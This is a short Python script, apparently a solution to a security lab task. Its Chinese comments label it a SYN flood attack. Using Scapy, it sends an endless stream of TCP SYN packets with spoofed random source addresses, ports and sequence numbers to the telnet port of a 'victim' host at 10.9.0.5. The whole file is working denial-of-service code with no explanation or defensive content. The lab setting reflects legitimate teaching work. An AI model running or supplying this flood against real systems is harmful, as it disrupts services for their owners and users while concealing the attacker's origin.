#!/usr/bin/env python3
"""任务 1:SYN 泛洪攻击(Python 版)
向 victim(10.9.0.5)的 telnet 端口发送伪造源 IP/端口/序号的 SYN。
"""

from scapy.all import IP, TCP, send
from ipaddress import IPv4Address
from random import getrandbits

ip = IP(dst="10.9.0.5")          # victim
tcp = TCP(dport=23, flags='S')   # telnet
pkt = ip / tcp

while True:
    pkt[IP].src = str(IPv4Address(getrandbits(32)))   # 随机源 IP
    pkt[TCP].sport = getrandbits(16)                  # 随机源端口
    pkt[TCP].seq = getrandbits(32)                    # 随机序列号
    send(pkt, verbose=0)
